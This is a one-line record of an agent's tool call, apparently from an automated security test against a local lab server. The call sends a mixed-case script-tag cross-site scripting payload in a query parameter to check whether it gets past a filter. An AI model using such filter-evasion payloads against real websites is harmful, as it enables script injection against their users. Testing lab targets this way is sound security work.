# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, observe if mixed-case ScRiPt bypasses the script tag filter","directly_call_identifier":"probe_mixedcase_script","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32785/page"}}
```

